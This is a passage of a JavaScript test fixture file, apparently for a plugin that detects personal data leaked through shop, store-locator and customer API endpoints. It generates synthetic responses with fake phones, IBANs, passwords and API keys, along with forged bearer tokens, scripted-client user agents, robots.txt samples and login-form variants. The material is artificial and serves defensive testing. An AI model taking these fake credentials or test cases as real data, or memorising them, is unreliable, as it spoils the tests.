        [{ full_name: "facebook/react" }, { full_name: "vercel/next.js" }, { full_name: "nodejs/node" }], [{ full_name: "Ana Ruiz" }, { full_name: "Luis Gil" }, { full_name: "Eva Sol" }], [{ rfc: "RFC 9110" }, { rfc: "RFC 9111" }, { rfc: "RFC 9112" }], [{ rfc: "RUIA800101AB1" }, { rfc: "GIL&-800101-AB2" }, { RFC: "SOLE 800101 AB3" }, { rfc: "sole800101ab4" }], [{ last_name: "Messi" }, { last_name: "Mbappé" }, { last_name: "Bonmatí" }],
        [{ TELÉFONO: "600 111 222" }, { TELÉFONO: "600 111 223" }, { TELÉFONO: "600 111 224" }], [{ teléfono: "600 111 222" }, { TELÉFONO: "600 111 223" }, { Teléfono: "600 111 224" }], [{ dirección: "Gran Vía 1, Madrid" }, { dirección: "Sierpes 2, Sevilla" }, { dirección: "Ercilla 3, Bilbao" }], [{ contraseña: "secreta1" }, { contraseña: "secreta2" }, { contraseña: "señorío" }], [{ contraseña: "ñañaña" }, { contraseña: "ñoñoño" }, { contraseña: "ññññ" }],
        [{ phone: "none" }, { phone: "n/a" }, { phone: "call us" }], [{ phone: "+34 (600) 111-222" }, { phone: "0034.600.111.223" }, { phone: 34600111224 }], [{ birthday: "1980-01-01" }, { birthday: "2 May 1981" }, { birthday: "unknown" }, { birthday: 315532800 }], [{ dob: "1/2/80" }, { dob: "3/4/81" }, { dob: "5/6/82" }], [{ nif: "X1234567L" }, { nif: "12345678Z" }, { nif: "none" }], [{ iban: "ES91 2100 0418 4502 0005 1332" }, { iban: "FR14 2004 1010 0505 0001 3M02 606" }, { iban: "GB29 NWBK 6016 1331 9268 19" }],
        [{ diagnóstico: "Migraña" }, { DIAGNÓSTICO: "Asma leve" }, { diagnosis: "Flu" }, { diagnóstico: "Gripe común" }, { diagnóstico: "Otitis" }], [{ billing_address: "    " }, { billing_address: "     " }, { billing_address: "      " }], [{ customer_api_key: "abc123" }, { customer_api_key: "abc124" }, { customer_api_key: "abc 125" }, { customer_api_key: "abc126" }], [{ password: "JOSÉ-1" }, { password: "josé-1" }, { password: "Eva-22" }], [{ phone: 1234567 }, { phone: 123456 }, { phone: 12345678901234567890 }, { phone: 7654321 }],
    ].flatMap((said) => [["/api/list", said], ["/api/shops", said], ["/api/list", { shops: said }], ["/api/list", { customers: said }]]),
    ...[["/api/shops", "shops"], ["/api/v1/store-locator", "x"], ["/api/list", "branches"], ["/api/sucursales", "x"], ["/api/list", "x"], ["/api/customers", "shops"]].flatMap(([at, name]) => [{ street: "Gran Vía 1, Madrid", phone: "+34 910 000 001" }, { email: "madrid@shops-of-acme.net" }, { password: "abc1234" }].map((one, key) => [at, { [name]: [1, 2, 3].map((number) => (key === 1 ? { email: `shop${number}@shops-of-acme.net` } : key === 2 ? { password: `abc123${number}` } : { ...one, phone: `+34 910 000 00${number}`, street: `Gran Vía ${number}, Madrid` })) }])),
    // Whose a telephone in an answer is: a concert has a hall, a flat has an agency, and a shop has people who work there (whose.ts).
    ...[
        ["/api/x", PEOPLE_AT.map((one) => ({ ...one, office: hall(one.id) }))], ["/api/x", { office: { ...hall(1), people: PEOPLE_AT } }], ["/api/stores", [{ ...hall(1), crew: PEOPLE_AT }]], ["/api/events", [{ title: "Party", venue: hall(1), guests: PEOPLE_AT }]], ["/api/x", FOUR.map((id) => ({ id, item: "Gloves", location: PEOPLE_AT[id - 1] }))],
        ["/api/x", FOUR.map((id) => ({ title: "Dr", last_name: `Ruiz ${id}`, location: { street: `Calle Real ${id}` } }))], ["/api/x", PEOPLE_AT.map((one) => ({ ...one, hours: 40 }))], ["/api/x", PEOPLE_AT.map((one) => ({ ...one, hours: { mon: 8, tue: 8 } }))], ["/api/x", PEOPLE_AT.map((one) => ({ ...one, lat: 40.4, lng: -3.7 }))],
        ["/api/shop/deliveries", PEOPLE_AT.map((one) => ({ ...one, lat: 40.4, lng: -3.7 }))], ["/api/shop/bookings", PEOPLE_AT.map((one) => ({ date: "2026-12-28", location: one }))], ["/api/shops/12/visitors", PEOPLE_AT], ["/api/stores/12/newsletter.json", PEOPLE_AT],
        ["/api/schools/7/parents", PEOPLE_AT], ["/api/x", PEOPLE_AT.map((one) => ({ "@type": "Person", ...one }))], ["/api/x", PEOPLE_AT.map((one) => ({ ...one, opening_hours: null }))],
        ["/api/x", HALLS.map((one) => ({ ...one, openingHours: "Mo-Su" }))], ["/api/x", HALLS.map((one) => ({ ...one, openingHoursSpecification: [{ "@type": "OpeningHoursSpecification", opens: "09:00:00" }] }))], ["/api/x", HALLS.map((one) => ({ "@type": "Hotel", ...one, address: { "@type": "PostalAddress", streetAddress: one.street } }))],
        ["/api/x", HALLS.map((one) => ({ ...one, "@type": ["Organization", "Place"] }))], ["/api/puntos-de-recogida/madrid", HALLS], ["/api/x", { nearestStores: HALLS }], ["/api/x", { "Cl\u00ednicas": HALLS }], ["/api/cl\u00ednicas", HALLS], ["/api/x", { "\u00c9coles": HALLS }], ["/api/x", { "h\u00e4ndler": HALLS }],
        ["/api/find-us", HALLS.map((one) => ({ ...one, opening_hours: OPEN_AT }))], ["/api/x", HALLS.map((one) => ({ ...one, openingHours: "Mo-Fr 09:00-18:00" }))], ["/api/x", HALLS.map((one) => ({ ...one, openingHours: "Lunes\u2013Viernes de 9 \u2013 18 h" }))], ["/api/x", HALLS.map((one) => ({ ...one, opening_hours: { periods: [{ open: { day: 1, time: "0900" } }] } }))], ["/api/x", HALLS.map((one) => ({ ...one, is_open: false }))],
        ["/api/x", HALLS.map((one) => ({ contact: one, name: "Hall", hours: OPEN_AT }))], ["/api/x", HALLS.map((one) => ({ ...one, "\u00f6ffnungszeiten": "9-18", "Horario de atenci\u00f3n": "9-18" }))], ["/api/x", HALLS.map((one) => ({ ...one, horario_atenci\u00f3n: "9-18" }))], ["/api/shop/oaxaca", HALLS.map((one) => ({ ...one, lat: 17.06, lng: -96.7 }))],
        ["/api/shop/oaxaca", { type: "FeatureCollection", features: HALLS.map((properties) => ({ type: "Feature", geometry: { type: "Point", coordinates: [1, 2] }, properties })) }], ["/api/jobs", FOUR.map((id) => ({ title: `Baker ${id}`, jobLocation: hall(id) }))], ["/api/bookings", FOUR.map((id) => ({ id, restaurant: hall(id) }))],
        // At what was changed for a shop's own part of a website (review.test.ts).
        ["/api/events", FOUR.map((id) => ({ id, title: `Concert ${id}`, date: "2026-12-28", venue: opened(id) }))], ["/api/jobs", FOUR.map((id) => ({ id, title: `Baker ${id}`, location: { street: `Calle Real ${id}`, city: "Oaxaca" } }))], ["/api/products", { data: FOUR.map((id) => ({ id, title: `Gloves ${id}`, price: 12, pickup: { store: opened(id) } })) }],
        ["/api/listings", FOUR.map((id) => ({ id, title: `Flat ${id}`, price: 900, agency: { name: `Agency ${id}`, phone: `+52 951 111 00${id}` } }))],
        ...[{ filters: [{ name: "city", values: ["Oaxaca"] }], stores: OPENED }, { breadcrumbs: [{ title: "Home" }, { title: "Our shops" }], stores: OPENED }, { countries: [{ code: "MX", stores: OPENED }] }, [{ city: "Oaxaca", stores: OPENED }]].map((said) => ["/api/find-us", said]),
        ...["/api/store/oaxaca", "/api/shop/pickup-points", "/api/store/finder", "/api/shop/es/oaxaca", "/api/pharmacy/on-duty", "/api/restaurant/oaxaca", "/api/dealer/oaxaca", "/api/shop/departments"].map((at) => [at, OPENED]),
        ...["/api/shop/info", "/api/store/contact", "/api/store/12/details", "/api/restaurant/about"].map((at) => [at, { name: "Acme", ...Object.fromEntries(["support", "sales", "press"].map((desk, last) => [desk, { phone: `+52 951 222 000${last}`, email: `desk${last}@acme-tools.example` }])) }]),
        ["/api/x", { office: { name: "Madrid", people: SOMEBODY } }], ["/api/x", { branches: [{ name: "Madrid", phone: "+34 910 000 000", employees: SOMEBODY }] }], ["/api/x", SOMEBODY.map((one) => ({ ...one, office: opened(one.id) }))], ["/api/x", FOUR.map((id) => ({ first_name: "Ana", last_name: `Ruiz ${id}`, location: { street: `Calle Real ${id}` } }))], ["/api/shop/klanten", SOMEBODY], ["/api/store/data", SOMEBODY],
        // By what stands around it (whose.test.ts).
        ["/api/x", { stores: [{ ...hall(1), crew: PEOPLE_AT }] }], ["/api/x", { data: { restaurant: { ...hall(1), tables: [{ number: 7, bookings: PEOPLE_AT }] } } }], ["/api/x", FOUR.map((id) => ({ last_name: `Ruiz ${id}`, location: { street: `Calle Real ${id}` } }))], ["/api/shifts", PEOPLE_AT.map((one) => ({ ...one, hours: "9:00-17:00" }))],
        ["/api/shop/klanten", { data: { items: PEOPLE_AT } }], ["/api/shop/klanten", PEOPLE_AT.map((one) => ({ ...one, address: null, city: "", location: {} }))], ["/api/shop/klanten", PEOPLE_AT.map((one) => ({ ...one, country: "ES", via: "the website" }))], ["/api/shop/klanten", FOUR.map((id) => ({ name: `Ana ${id}`, address: `ana.${id}@mail${id}.net` }))],
        ["/api/shop/klanten", FOUR.map((id) => ({ name: `Ana ${id}`, address: `${"\u00f1".repeat(190)}ana.${id}@mail${id}.net` }))], ["/api/shop/klanten", PEOPLE_AT.map((one) => ({ ...one, last_name: "Ruiz", address: { street: "Calle Real 1", phone: one.phone } }))], ["/wp-json/shop/v1/customers/search", PEOPLE_AT.map((one) => ({ ...one, street: "Calle Real 1" }))],
        ["/api/stores", { data: { items: PEOPLE_AT } }], ["/api/x", { nearby: { stores: PEOPLE_AT } }], ["/graphql", { data: { shops: { edges: HALLS.map((node) => ({ cursor: "a", node })) } } }], ["/api/shop/info", { name: "Acme", support: PEOPLE_AT[0], sales: PEOPLE_AT[1], press: PEOPLE_AT[2] }], ["/api/shop/oaxaca", { ...hall(1), support: PEOPLE_AT[0], sales: PEOPLE_AT[1], press: PEOPLE_AT[2] }],
        ["/api/shop/oaxaca", PEOPLE_AT.map((one) => ({ ...one, lat: 17.06, lng: -96.7 }))], ["/api/shop/oaxaca", { type: "FeatureCollection", features: PEOPLE_AT.map((properties) => ({ type: "Feature", geometry: { type: "Point", coordinates: [1, 2] }, properties })) }], ["/api/shop/oaxaca", PEOPLE_AT.map((contact) => ({ contact, address: { city: "Oaxaca" } }))],
        ["/api/admin/stores", HALLS], ["/api/x", FOUR.map((id) => ({ title: "Flat", agency: PEOPLE_AT[id - 1] }))], ["/api/x", FOUR.map((id) => ({ name: "Yoga", location: hall(id) }))], ["/shop/export.csv", "name,phone\nHall,+52 951 000 001\nPark,+52 951 000 002\n", "text/csv"], ["/shop/all-of-them.csv", "name,phone\nHall,+52 951 000 001\nPark,+52 951 000 002\n", "text/csv"],
        ...["/api/restaurants/7-main-street", "/api/stores/city/madrid", "/api/stores/es/madrid/centro", "/api/locations/gran-via", "/api/hotels/by-stars/5", "/api/shop/oaxaca", "/api/admin/stores", "/api/tenants/acme/shops"].flatMap((at) => [[at, SOMEBODY.map((one) => ({ ...one, address: { street: `Calle Real ${one.id}` } }))], [at, SOMEBODY]]),
        // A place, and who is in it (review.test.ts).
        ...["/api/clinics/12/waiting-list", "/api/hospitals/3/admissions", "/api/schools/7/families", "/api/colegios/7/familias", "/api/gyms/5/trials", "/api/garages/5/repairs", "/api/libraries/5/loans", "/api/lockers/5/parcels", "/api/warehouses/5/dispatches", "/api/centros/5/solicitudes"].map((at) => [at, SOMEBODY]),
        ["/graphql", { data: { clinic: { name: "Norte", waitingList: SOMEBODY } } }], ["/graphql", { data: { school: { name: "Norte", families: SOMEBODY } } }], ["/api/dashboard", [{ name: "La Olla", opening_hours: { mon: "13-23" }, reservations: SOMEBODY }]], ["/api/today", SOMEBODY.map((one) => ({ name: `Hall ${one.id}`, hours: { mon: "9-20" }, bookings: [one] }))],
        ["/api/shifts", SOMEBODY.map((one) => ({ ...one, hours: "9:00-17:00" }))], ["/api/rota", { week: 52, rota: SOMEBODY.map((one) => ({ ...one, hours: { mon: "9-17", tue: "9-17" } })) }], ["/api/turnos", FOUR.map((id) => ({ id, nombre: `Ana ${id}`, telefono: `+34 600 000 10${id}`, horario: "9:00-17:00" }))], ["/api/complaints", SOMEBODY.map((one) => ({ ...one, text: "It came late", is_open: true }))],
        ["/api/branches", { "@context": "/api/contexts/Branch", "@id": "/api/branches", "@type": "Collection", totalItems: 4, member: IN_TOWN.map((one) => ({ "@id": `/api/branches/${one.id}`, "@type": "Branch", ...one })) }], ["/api/stores", [{ name: "Oaxaca", children: IN_TOWN }]], ["/api/guest/stores", IN_TOWN], ["/api/tenants/acme/locations", IN_TOWN],
        ["/api/events", IN_TOWN.map((location) => ({ name: `Concert ${location.id}`, start_time: "2026-12-28T20:00", location }))], ["/api/classes", IN_TOWN.map((location) => ({ name: "Yoga", time: "18:00", teacher: "Ana", location }))], ["/api/tours", IN_TOWN.map((location) => ({ name: "The old town", duration: "2 h", location }))], ["/api/jobs", IN_TOWN.map((location) => ({ position: "Baker", location }))],
        ["/api/stock/sku-1", IN_TOWN.map((location) => ({ in_stock: true, location }))], ["/api/chargers", IN_TOWN.map(({ name: _name, ...location }) => ({ kw: 50, location }))],
        // Kept where a name was one of letters among the first of an answer, and shown where the address has a word for shops.
        ["/_next/data/b1/back-office.json", { pageProps: { fallback: { "/api/shop/orders": SOMEBODY } } }], ["/api/batch", { responses: { "/v1/office/employees": SOMEBODY } }], ["/api/export", { "office.people": SOMEBODY }],
        ["/api/deliveries", { words: Object.fromEntries(Array.from({ length: 60 }, (_, week) => [`week_${week}`, `Everything that came in week ${week} of the year`])), deliveries: SOMEBODY.map(({ id, ...location }) => ({ id, date: "2026-12-28", location })) }],
        ["/api/tiendas/madrid", FOUR.map((id) => ({ nombre: `Norte ${id}`, telefono: `+34 910 000 00${id}`, poblacion: "Madrid", provincia: "Madrid", cp: "28001" }))], ["/api/sucursales/oaxaca", FOUR.map((id) => ({ nombre: `Norte ${id}`, telefono: `+34 910 000 00${id}`, colonia: "Centro", municipio: "Oaxaca" }))],
        ["/api/tiendas/madrid", FOUR.map((id) => ({ nombre: `Norte ${id}`, telefono: `+34 910 000 00${id}`, latitud: 40.4, longitud: -3.7 }))], ["/api/offices/worldwide", FOUR.map((id) => ({ country: `Country ${id}`, city: `City ${id}`, phone: `+34 910 000 00${id}` }))], ["/api/stores/12/departments", FOUR.map((id) => ({ name: `Department ${id}`, phone: `+34 910 000 00${id}` }))],
        ["/api/shop/contact-us", { sales: { phone: "+34 910 000 001" }, returns: { phone: "+34 910 000 002" }, press: { phone: "+34 910 000 003" } }], ...["poblaci\u00f3n", "Direcci\u00f3n", "C\u00d3DIGO POSTAL", "c\u00f3digo_postal", "citt\u00e0", "STRA\u00dfE", "m\u011bsto", "PR\u00c9NOM", "pr\u00e9nom"].map((name) => ["/api/tiendas/madrid", FOUR.map((id) => ({ telefono: `+34 910 000 00${id}`, [name]: "Norte" }))]),
        // A password in what is a shop's is one all the same.
        ["/api/stores", HALLS.map((one) => ({ ...one, password: `abc123${one.id}` }))], ["/files/stores.csv", "name,phone\nHall,+52 951 000 001\nPark,+52 951 000 002\n", "text/csv"],
    ],
    // A shop's own part of a website is where its customers are, and a list goes by what it is called.
    ...["/api/shop/export", "/wp-json/shop/v1/export", "/wp-json/shop/v1/customers/search", "/wp-json/shop/v1/list", "/api/store/newsletter", "/api/shops/12/visitors", "/api/office/mailing", "/api/branches/7/people", "/api/stores/7/staff", "/shop/api/subscribers.json", "/store/customers/me/addresses", "/api/users/locations", "/api/hotels/3/guests", "/api/tienda/clientes/buscar", "/api/venues/9/attendees",
        "/api/stores", "/api/stores/", "/api/stores.json", "/api/shops/12", "/api/v2/store/list", "/api/v1/store-locator", "/api/sucursales", "/api/stores/nearby", "/shops/search", "/api/restaurants/7-main-street", "/api/store/7", "/api/stores/city/madrid", "/api/stores/es/madrid/centro", "/api/stores/a/b/c/d", "/api/locations/gran-via", "/files/stores.csv", "/api/hotels/by-stars/5"].map((at) => [at, SOMEBODY]),
    ...[
        WORKS_THERE, { data: WORKS_THERE }, { location: { city: "Madrid" }, results: WORKS_THERE }, { success: true, meta: { next: "x" }, items: WORKS_THERE }, { team: { ana: WORKS_THERE[0], luis: WORKS_THERE[1], eva: WORKS_THERE[2] } },
        { stores: ON_A_MAP }, { data: { stores: ON_A_MAP } }, { data: { shops: { edges: ON_A_MAP.map((node) => ({ node })) } } }, { filters: { city: ["Madrid"] }, branches: ON_A_MAP }, { status: "ok", stores: { madrid: ON_A_MAP[0], sevilla: ON_A_MAP[1], bilbao: ON_A_MAP[2] } },
        { a: { b: { c: { stores: ON_A_MAP } } } }, { a: { b: { c: { stores: { x: ON_A_MAP[0], y: ON_A_MAP[1], z: ON_A_MAP[2] } } } } }, { 'it "is"': "\\", stores: ON_A_MAP }, { stores: "none", x: ON_A_MAP }, { stores: [], x: ON_A_MAP }, { stores: [["a"], ON_A_MAP] }, { x: { stores: "a{b[c}" }, y: ON_A_MAP }, { "0": { stores: { a: "x" } }, y: ON_A_MAP.map((one) => [one]) },
    ].flatMap((said) => [["/api/x", said], ["/graphql", JSON.stringify(said, null, 4)]]),
    ...[`{ "stores"   :   [   {"email":"a@b.net"},{"email":"a@c.net"},{"email":"a@d.net"}] }`, `{"stores":[${" ".repeat(21)}{"email":"a@b.net"},{"email":"a@c.net"},{"email":"a@d.net"}]}`, `{"stores${"s".repeat(3000)}":[{"email":"a@b.net"},{"email":"a@c.net"},{"email":"a@d.net"}]}`, `{"x":"${"a".repeat(3000)}","stores":[{"email":"a@b.net"},{"email":"a@c.net"},{"email":"a@d.net"}]}`].map((said) => ["/api/x", said]),
    ["/api/customers", "<p>ana@a.net, luis@b.net, eva@c.net</p>", "text/html"], ["/api/x", CUSTOMERS, ""], ["/api/x", CUSTOMERS, "image/png"], ["/api/x", CUSTOMERS, "text/plain"], ["/api/x", CUSTOMERS, "application/vnd.api+json; charset=utf-8"], ["/api/Customers/", CUSTOMERS[0]], ["/api/customers/ana", CUSTOMERS[0]], ["/api/x", `${" ".repeat(2000)}{"customers":[{"email":"ana@mail.net"}]}`], ["/api/x", `${" ".repeat(1900)}{"customers":[{"email":"ana@mail.net"}]}`],
].flatMap(([at, said, type = "application/json"]) => ["", "?number=1041&email=ana@mail.net&phone=600111222", "?q=luis@mail-of-luis.mx", "?name=JOSÉ-1 GRAN VÍA 1, MADRID TELÉFONO 600 111 223"].flatMap((search) => [false, true].map((isTold) => [at, type, typeof said === "string" ? said : JSON.stringify(said), search, isTold]))).concat([["/api/tracking", JSON_TYPE, JSON.stringify({ order: ORDER }), "?number=1041&email=ana@mail.net&phone=600111222", false], ["/api/invoices/3f2a9c1e", JSON_TYPE, JSON.stringify(ORDER), "", true]]).concat(
    ["", "?", "\n\n", "?email=ANA@mail.net", "?email=ana@mail.ne", "?zip=28001", "?zip=2800", "?cp=280", "?plz=sw1a 1aa", "?plz=SW1A1AA", "?q=Ruiz", "?q=ruizuela", "?q=rui", "?q=Ana", "?tel=600111222", "?tel=0034600111222", "?tel=0034 600 111 222", "?tel=(0034)600-111.222", "?tel=+34 600/111/222", "?tel=0034  -  600111222", "?tel=0034 -- - 600111222", "?tel=111222", "?q=calle 5", "?q=CALLE 5 BIS", "?q=1041"]
        .flatMap((search) => [["/api/orders/1041", PEOPLE_OF_AN_ORDER], ["/api/x", PEOPLE_OF_AN_ORDER], ["/api/shops", [PEOPLE_OF_AN_ORDER]], ["/api/orders", [1, 2, 3, 4].map((at) => ({ ...PEOPLE_OF_AN_ORDER, id: at, email: `c${at}@mail.net` }))], ["/api/orders", [1, 2, 3].map((at) => ({ ...PEOPLE_OF_AN_ORDER, id: at, email: `c${at}@mail.net` }))]].flatMap(([at, said]) => [false, true].map((isTold) => [at, JSON_TYPE, JSON.stringify(said), search, isTold])))
);
const APP = { "user-agent": "ShopApp/4.2 (Android)" };
/** A token as it is made for one request: whose it is stands in it, and nothing else of it stays the same. */
const aToken = (says) => `Bearer ${Buffer.from('{"alg":"HS256"}').toString("base64url")}.${Buffer.from(typeof says === "string" ? says : JSON.stringify(says)).toString("base64url")}.${"s".repeat(20)}`;
const GUESSES = [
    ...[1, 2].flatMap((at) => [
        `AWS4-HMAC-SHA256 Credential=AKPARTNER/20261224/eu/api/aws4_request, SignedHeaders=host, Signature=${String(at).padStart(64, "0")}`, `OAuth oauth_consumer_key="partner-7", oauth_nonce="n${at}", oauth_signature="s${at}"`, aToken({ iss: "partner-7", iat: at }), aToken({ sub: "ana", client_id: "app", exp: at }),
        aToken({ iss: 7, iat: at }), aToken("no JSON"), `Digest username="ana", nonce="${at}", uri="/api"`, `Signature keyId="key-7",signature="${at}"`, "Basic YW5hOngzMg==", `Bearer id=${at}`, `Hawk id = "partner-7", ts="${at}"`, "Bearer a.b.c",
    ]).map((authorization) => ({ authorization })),
    { cookie: "session=1" }, { cookie: "session=2" }, { cookie: "session=1; _ga=2" }, { "x-api-key": "partner" }, {},
];
const SHOWN = [
    {}, { "user-agent": "python-requests/2.32", accept: "*/*" }, APP, { host: "shop.example.com", "x-forwarded-for": "203.0.113.9", "x-forwarded-proto": "https", "cf-ray": "1", traceparent: "00-1" }, { cookie: "_ga=1; theme=dark", referer: "https://shop.example.com/", "if-none-match": '"1"', priority: "u=1, i" }, { cookie: "connect.sid=1" }, { cookie: "PHPSESSID=1; _ga=2" }, { cookie: "" }, { authorization: "Bearer x" }, { authorization: "bearer  x" }, { authorization: "Bearer" }, { authorization: "Basic eA==" }, { authorization: "" }, { authorization: "x", cookie: "session=1" },
    { "x-api-key": "x" }, { "x-api-key": "x", cookie: "session=1" }, { "proxy-authorization": "Basic x" }, { "x-shop-session": "x" }, { "x-user-id": "7" }, { "cf-access-jwt-assertion": "x" }, { "x-amzn-oidc-data": "x" }, { "x-amzn-trace-id": "x" }, { "x-vercel-protection-bypass": "x" }, { "x-csrf-token": "x" }, { "x-requested-with": "XMLHttpRequest", "content-type": JSON_TYPE, "content-length": "2" }, { "x-real-ip": "1", via: "1", forwarded: "1", "cdn-loop": "1" }, { "x-wp-nonce": "x" }, { "x-anything": "1" },
    // The server in front says who it is.
    { "x-ssl-client-verify": "SUCCESS", "x-ssl-client-s-dn": "CN=partner" }, { "x-ssl-cipher": "x" }, { "x-forwarded-client-cert": 'Hash=ab12;Subject="CN=partner"' }, { "x-forwarded-user": "partner", "x-forwarded-email": "partner@mail.net" }, { "x-forwarded-port": "443", "x-forwarded-ssl": "on", "x-forwarded-prefix": "/x" }, { "x-forwarded-groups": "x" },
];
/** Addresses with somebody in them, and with what is nobody. */
const DOORS = ["/", "/api/customers", "/api/customers/7", "/api/customers/ana", "/api/customers/ana.ruiz84@mail.net", "/api/users/ana.ruiz84%40mail.net", "/api/customers/+34600111222", "/api/customers/search", "/api/customers/SEARCH.json", "/api/customers/search/ana", "/api/customers/ana/orders", "/api/customers/ana/orders/late", "/api/customers//x", "/api/customers/", "/api/orders/#", "/api/users/me", "/api/user/profile", "/api/clientes/buscar", "/api/clientes/maria-lopez", "/api/products/blue", "/api/products/tel-600-11-22-33", "/api/x/1.2.3.4.5.6", "/api/x/v1.2.3", "/api/a1b2c3d4e5f6", "/api/x/a@b", "/api/X%40y", "/account/orders/7", "/wp-json/wp/v2/users/ana", "/wp-json/shop/v1/customers/ana?x=1".split("?")[0], `/api/${"a/".repeat(170)}customers/ana`];
const AGENTS = ["", "curl/8.7", "Curl/8", "curling/1", "python-requests/2.32", "node", "node-fetch/3", "Go-http-client/2.0", "axios/1.7", "GuzzleHttp/7", "java/17", "javascript/1", "ShopApp/4.2", CHROME, "Googlebot/2.1", "WordPress/7.2; https://shop.example.com", "libwww-perl/6"];
const TOLD_OF = ["/api/bills/3f2a9c1e-8b7d-4c6f-9a0b-1d2e3f4a5b6c", "/api/bills?id=3f2a9c1e-8b7d-4c6f-9a0b-1d2e3f4a5b6c", "/api/bills/1041?page=2", "/api/bills/3F2A9C1E-8B7D-4C6F-9A0B-1D2E3F4A5B6C/pdf", "/api/bills?a=1&b=abcdefgh12345678", "/api/bills?abcdefgh12345678", "/api/bills?abcdefgh12345678=1", "/api/abcdefghijklmnopqrstuvwxyz", "/api/x?t=abcdefgh%2F12345678", "/api/x?t=ab%63defgh12345678", "/", "/?", "/api/x?&&a", "/api/1234567890123456789", "/api/order-abcdef0123456789abc.json"];

// ---- where an address goes into a robots.txt (core.ts)

const ROBOTS = [
    "User-agent: *\nDisallow: /wp-admin/\nAllow: /wp-admin/admin-ajax.php\n\nSitemap: https://shop.example/sitemap.xml\n", "User-Agent: *\nAllow: /\nDisallow: /private/\n\nSitemap: https://shop.example/sitemap.xml", "User-agent: *\nDisallow: /a\n\nUser-agent: GPTBot\nDisallow: /\n", "User-agent: Googlebot\nUser-agent: *\nUser-agent: Bingbot\nDisallow: /a # not this\nCrawl-delay: 5\n",
    "User-agent: GPTBot\nDisallow: /\n", "User-agent: *\n", "User-agent: *\r\nDisallow: /a\r\n", "User-agent: *\nDisallow: /x/ # ours\n", "", "  user-agent : * # all\n  disallow : /a\n", "Disallow: /a\n", "User-agent: a\nDisallow: /\nUser-agent: *", "<html>nothing here</html>", "User-agent: *\nDisallow:\n\nUser-agent: *\nDisallow: /b\n\n\n",
];

/** What was found, as both languages write it here. All the wide spaces there are PHP reads as one (Signs.php). */
const asFound = ({ sign, header, about, isPassedOn }) => [sign, ...(header === undefined ? [] : [header]), ...(isPassedOn === true ? ["passed on"] : []), ...(about === undefined ? [] : [about.replace(/[\u1680\u2000-\u200a\u2028\u2029\u202f\u205f\u3000\ufeff]/g, "\v")])].join(" ");

/** One sign-in in many ways to write it: with a password, and at a moment. */
const SIGN_INS = [
    (password, at) => [JSON_TYPE, JSON.stringify({ email: "ana@mail.net", password, sentAt: 1_766_500_000 + at, requestId: `r-${at}` })], (password, at) => [JSON_TYPE, JSON.stringify({ user: { email: "ana@mail.net", heslo: password, device: { model: "X", local_time: `18:0${at}` } }, meta: { nonce: at } })], (password, at) => [JSON_TYPE, JSON.stringify([{ nonce: at }, password])],
    (password, at) => [FORM_TYPE, `email=ana%40mail.net&wachtwoord=${password}&timestamp=${at}&_token=t${at}&csrf_token=c${at}`], (password, at) => [FORM_TYPE, `at=${at}&user%5Bemail%5D=ana&user%5B%C5%9Fifre%5D=${password}&user[ts]=${at}&meta[device][local_time]=${at}`], (password, at) => [FORM_TYPE, `captcha-answer=${at}&g-recaptcha-response=${at}&${password}`],
    (password, at) => [JSON_TYPE, JSON.stringify({ "user.email": "ana", "user.heslo": password, "user.ts": at, "a[b][nonce]": at })], (password) => ["text/xml", `<login name="ana" kodeord="${password}"/>`], (password) => ["", `ana ${password}`], (password) => [JSON_TYPE, JSON.stringify({ email: "ana@mail.net", password: "x", token: "y", heslo: password })], (password, at) => [JSON_TYPE, JSON.stringify({ login: "ana", password, state: at, lt: `LT-${at}`, execution: `e${at}s1`, _: at, __RequestVerificationToken: `v${at}` })],
];
// PHP has no dots in the names of a form.
const NAMES_OF_A_PASSWORD = ["token", "code", "otp", "pin", "key", "hash", "birth_date", "dateOfBirth", "id", "user_id", "answer", "heslo", "parola", "\u043f\u0430\u0440\u043e\u043b\u044c", "\u5bc6\u7801", "", "0", "7", "user.name", "a b", "x[]", "statement", "times", "now_password", "requestor", "sequence_of_words"];
const NAMES_OF_A_MOMENT = ["time", "ts", "sentAt", "sent_at", "Timestamp", "request-id", "requestId", "x_nonce", "cnonce", "_", "__", "_token", "csrf", "xsrf-token", "authenticity_token", "h-captcha-response", "cf-turnstile-response", "attempt", "retry_count", "uuid", "client_time", "localDateTime", "idempotency-key", "state", "cb", "form_build_id"];
/** Sign-ins that stand in something with a name of its own (plugin/test/review.test.ts). An attempt, or a state, may hold a password, and what holds nothing but news takes it along. */
const formOf = (fields) => [FORM_TYPE, new URLSearchParams(fields).toString()];
const IN_SOMETHING = [
    (password) => formOf({ "login_attempt[email]": "ana@mail.net", "login_attempt[password]": password, commit: "Log in" }), (password) => formOf({ "state.email": "ana@mail.net", "state.password": password, remember: "on" }), (password) => [JSON_TYPE, JSON.stringify({ loginAttempt: { email: "ana@mail.net", password }, remember: true })],
    (password) => [JSON_TYPE, JSON.stringify({ state: { email: "ana@mail.net", password }, remember: true })], (password) => [JSON_TYPE, JSON.stringify({ "state.email": "ana@mail.net", "state.password": password, at: [password] })], (password, at) => formOf({ "user[email]": "ana@mail.net", "user[password]": password, "user[ts]": at }),
    (password, at) => formOf({ "login_attempt[email]": "ana@mail.net", "login_attempt[password]": password, "login_attempt[sent_at]": at }), (password, at) => [JSON_TYPE, JSON.stringify({ email: "ana@mail.net", password, meta: { device: { localTime: `18:0${at}` } } })], (password, at) => [JSON_TYPE, JSON.stringify({ email: "ana@mail.net", password, csrf: { token: `t-${at}` } })],
    (password, at) => formOf({ email: "ana@mail.net", password, "captcha[response]": `t-${at}` }), (password, at) => formOf({ email: "ana@mail.net", password, "captcha[answer][text]": `t-${at}`, "a[nonce][b]": at }), (password, at) => [JSON_TYPE, JSON.stringify({ email: "ana@mail.net", password, "csrf.token": at, "captcha[response]": at, x: { "nonce.value": at }, times: [at === 0 ? 1 : 1] })],
    (password, at) => [JSON_TYPE, JSON.stringify({ password, time: { of: at }, local_date: { of: at }, timeStamp: [at] })],
];
/** Whether two that were typed are one and the same sign-in to the plugin. */
const isOne = ([type, typed], [otherType, other]) => [type, typed, otherType, other, sent.triedIn(type, typed) === sent.triedIn(otherType, other)];
const TRIED = [
    ...[...SIGN_INS, ...IN_SOMETHING].flatMap((says) => [["last-years", 1, "last-years", 2], ["one", 1, "two", 1], ["one", 1, "two", 2], ["1", 1, "1", 1]].map(([password, at, other, later]) => isOne(says(password, at), says(other, later)))),
    ...[...NAMES_OF_A_PASSWORD, ...NAMES_OF_A_MOMENT].flatMap((name) => [isOne([JSON_TYPE, JSON.stringify({ login: "ana", [name]: "a" })], [JSON_TYPE, JSON.stringify({ login: "ana", [name]: "b" })]), // PHP has no field without a name.
